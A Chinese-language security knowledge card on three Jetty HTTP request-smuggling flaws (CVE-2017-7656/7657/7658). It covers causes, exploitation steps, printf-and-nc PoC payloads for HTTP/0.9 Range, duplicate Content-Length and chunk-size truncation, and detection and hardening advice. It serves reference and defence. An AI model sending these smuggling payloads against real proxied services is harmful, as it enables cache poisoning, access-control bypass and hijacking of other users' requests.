---
id: web-generic-http-smuggling-jetty-http09-double-cl-chunk-size-truncation
title: Jetty HTTP 请求走私三变体：HTTP/0.9 携带 Range、双 Content-Length、64 位 chunk size 截断（CVE-2017-7656/7657/7658）
type: scenario
domain: web
path: web/generic/http-smuggling
technique: jetty-http09-range-double-cl-chunk-size-smuggling
aliases:
- Jetty 请求走私
- CVE-2017-7656
- CVE-2017-7657
- CVE-2017-7658
- HTTP/0.9 Range 走私
- 双 Content-Length Jetty
- chunk size 截断走私
tags:
- java
- jetty
- http-smuggling
- request-smuggling
- content-length
- chunked
- http09
- cve
cve:
- CVE-2017-7656
- CVE-2017-7657
- CVE-2017-7658
severity: high
confidence: high
affected_versions: Jetty 9.2.25v20180606、9.3.24.v20180605、9.4.11.v20280605（原文版本标记；9.4.11 年份疑为笔误，实际发布版本为 9.4.11.v20180605，受影响区间为这些版本之前）
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V799
  verified_at: '2026-11-15T04:52:20+08:00'
  notes: 已对照原文与33图核对：HTTP/0.9+Range 返回 ', World'（图11）、双 Content-Length 三个请求返回两个 200（图12）、chunk size 1ff00000008 截断后两个请求均 200（图13）与卡一致。版本标记按原文保留并在 affected_versions 与正文标注 9.4.11.v20280605 年份疑为笔误（实际发布 9.4.11.v20180605，受影响为这些版本之前）。未验证点：未在真实代理后端复现走私效果；PoC 仅原文本机 Jetty 响应。
---

## 一句话结论

Jetty 9.2.25/9.3.24/9.4.11 之前的版本对 HTTP 报文边界处理过宽：纯 HTTP/0.9 请求仍会处理 `Range` 头、同一请求出现两个 `Content-Length` 时按与代理不同的值处理、chunk size 超过 32 位时被截断为低 32 位；三种差异都能让前后端对同一字节流解析出不同请求，形成 HTTP 请求走私（CVE-2017-7656/7657/7658）。

## 原理

- **HTTP/0.9 + Range（CVE-2017-7656）**：HTTP/0.9 请求本应没有请求头，只由 `GET /path\r\n` 构成。Jetty 仍然解析后续的 `Range: bytes=36-42` 并按范围返回响应体片段（原文对 `Hello, World` 返回 `, World`）。若前置代理把该请求当作 HTTP/1.x 并忽略/转发头部，或认为后面还有数据，就会与 Jetty 对同一个连接的字节归属判断不一致，后续请求可被夹带。
- **双 Content-Length（CVE-2017-7657）**：请求同时带 `Content-Length: 0` 与 `Content-Length: 45`。Jetty 采用其中一个值（原文行为等价于按 45 读取后续字节），把后面拼接到同一连接的下一个请求当作 body 的一部分；代理若采用另一个值，就会把同一段字节解释成独立的下一请求，形成 CL.CL 走私。原文发送三个 HTTP 请求，服务端返回两个 200，说明其中一段被吞并。
- **chunk size 截断（CVE-2017-7658）**：`Transfer-Encoding: chunked` 的 chunk 大小写成 `1ff00000008`（0x1FF00000008，超过 32 位）。Jetty 用 32 位整型保存 chunk 大小，截断后取低 32 位为 8，只消费 `abcdefgh` 8 字节；而按 64 位解析的代理会认为需要读取极大的 chunk，或拒绝请求，从而与 Jetty 对剩余字节的归属不同。原文在终止块后拼接第二个请求，服务端对两个请求都返回 200。
- **共同根因**：HTTP 解析器实现差异（RFC 7230 之前的宽松解析 + 整数宽度/头处理不一致）被走私利用；需要前后端共享 TCP 连接（反向代理/负载均衡复用后端连接）才能把「后端认为的请求」变成「前端的下一个用户请求」。

## 触发条件

- 使用受影响 Jetty 版本作为后端，且前面有反向代理、负载均衡或 CDN 复用后端连接。
- 代理与 Jetty 对 HTTP/0.9、重复 `Content-Length`、超长 chunk size 的处理不同；代理未把这些歧义请求规范化或拒绝。
- 攻击者能直接向代理发送原始字节（可用 nc/curl/Burp 构造，不受浏览器限制）。
- 需要实际影响（缓存投毒、绕过前端 ACL、劫持下一个用户请求）时，目标链路上有缓存或下一个受害者请求。

## 利用步骤

1. 确认后端为 Jetty 且版本在受影响区间；观察 `Server: Jetty(...)`。
2. HTTP/0.9 变体：`printf 'GET /?test=4564 HTTP/0.9\r\nRange: bytes=36-42\r\n\r\n' | nc target 8080`，观察是否按范围返回响应片段。
3. 双 CL 变体：发送带两个 `Content-Length` 的请求，后接一个正常请求，统计响应数量与内容，判断哪个 CL 生效、后续请求是否被吞并/提前开始。
4. chunk 截断变体：发送 chunk size 为 `1ff00000008` 的分块请求，后接第二个请求，观察 Jetty 是否把第二个请求当作独立请求响应。
5. 放到代理后端复现：用同一连接发送「前缀请求 + 走私请求」，观察代理是否把走私请求转发给下一个用户（缓存投毒）或是否绕过路径 ACL。

## PoC

原文在本机 Jetty 8994 端口验证的原始报文：

```text
# HTTP/0.9 + Range：响应为 "Hello, World" 的第 36-42 字节
printf 'GET /?test=4564 HTTP/0.9\r\n'\
'Range: bytes=36-42\r\n'\
'\r\n'\
|nc 127.0.0.1 8994

# 双 Content-Length：收到两个 HTTP/1.1 200
printf 'GET /?test=4970 HTTP/1.1\r\n'\
'Host: localhost\r\n'\
'Connection: keepalive\r\n'\
'Content-Length: 0\r\n'\
'Content-Length: 45\r\n'\
'\r\n'\
'GET /?test=4971 HTTP/1.1\r\n'\
'Host: localhost\r\n'\
'\r\n'\
'GET /?test=4972 HTTP/1.1\r\n'\
'Host: localhost\r\n'\
'\r\n'\
|nc 127.0.0.1 8994 | grep "HTTP"

# chunk size 0x1ff00000008 截断为 8
printf 'POST /?test=4975 HTTP/1.1\r\n'\
'Transfer-Encoding: chunked\r\n'\
'Content-Type: application/x-www-form-urlencoded\r\n'\
'Host: localhost\r\n'\
'\r\n'\
'1ff00000008\r\n'\
'abcdefgh\r\n'\
'\r\n'\
'0\r\n'\
'\r\n'\
'POST /?test=4976 HTTP/1.1\r\n'\
'Content-Length: 5\r\n'\
'Host: localhost\r\n'\
'\r\n'\
'\r\n'\
'0\r\n'\
'\r\n'\
|nc 127.0.0.1 8994|grep "HTTP/1.1"
```

## 变体与关联

- 变体：把 `Content-Length` 换成 `Transfer-Encoding: chunked` 与 CL 混用（TE.CL/CL.TE），或在 chunk size 里加入 `;` 扩展制造更多解析差异。
- 变体：HTTP/0.9 的 Range 响应可作为响应队列投毒的原语，配合缓存服务器把片段缓存给下一个用户。
- 关联：[[web-generic-http-smuggling-apache-modproxy-hop-by-hop-drop-xforwarded-spoof]]（另一组代理/后端报文处理差异）、[[web-generic-http-smuggling-haproxy-cve-2021-40346-content-length-overflow]]（Content-Length 溢出型走私，与 chunk size 截断同属整数/边界问题）。
- 边界：原文版本标记中 9.4.11 写作 `v20280605`，年份疑为笔误（按上下文应为 2018）；实际受影响区间以官方公告为准。三个 CVE 分别对应不同解析缺陷，不能互换 payload。

## 检测与防御

- 修复：升级 Jetty 到 9.2.25/9.3.24/9.4.12 及以上（以官方公告版本为准）；在代理层拒绝 HTTP/0.9、含多个 Content-Length 或 `Transfer-Encoding` 与 `Content-Length` 并存的请求。
- 防御：前置代理统一 HTTP 解析与规范化（如严格 RFC 7230 解析、拒绝歧义报文），并禁用后端连接复用或缩短 keep-alive。
- 检测：同一 TCP 连接上出现异常请求序列、响应数量与请求数量不一致；访问日志中出现 `HTTP/0.9`、重复 CL、超长 chunk size（如 `1ff00000008`）；缓存中出现不属于请求者上下文的响应。
- 加固：Jetty 开启严格的 HTTP 解析配置（按版本提供的 `HttpConfiguration` 选项），关闭 HTTP/0.9 支持，限制 chunk size 与头部长度。
